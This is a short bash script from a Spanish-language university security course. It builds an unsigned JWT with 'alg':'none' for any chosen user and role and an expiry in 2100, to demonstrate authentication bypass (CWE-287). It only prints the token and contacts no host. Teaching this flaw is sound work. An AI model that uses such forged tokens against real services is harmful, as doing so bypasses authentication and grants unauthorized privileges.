#!/usr/bin/env bash
# ============================================================================
#  forjar_token.sh  ·  Demostracion de CWE-287 ("alg":"none")
#  Seguridad en Desarrollo de Software (DSING007) — Universidad Nueva Galicia
#  Arma un pase JWT SIN FIRMA que dice ser del usuario y rol que tu elijas.
#  No se conecta a nada: solo IMPRIME el pase en pantalla.
#  Uso:  ./forjar_token.sh [usuario] [rol]     (por defecto: bruno docente)
# ============================================================================
set -euo pipefail
SUB="${1:-bruno}"                      # quien dice ser el pase ("sub")
ROL="${2:-docente}"                    # que rol dice tener

# b64url convierte texto a base64url: base64 normal, pero cambiando '+' por
# '-' y '/' por '_', y quitando el relleno '=' y los saltos de linea.
b64url() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }

# Pedazo 1, la cabecera: "alg":"none" = "este pase no trae firma".
CABECERA=$(b64url '{"alg":"none","typ":"JWT"}')
# Pedazo 2, los reclamos. exp = 1 de enero de 2100 (el inseguro ni lo mira).
RECLAMOS=$(b64url "{\"sub\":\"$SUB\",\"rol\":\"$ROL\",\"exp\":4102444800}")
# Pedazo 3, la firma: VACIO. Observa que el pase termina en un punto.
echo "${CABECERA}.${RECLAMOS}."
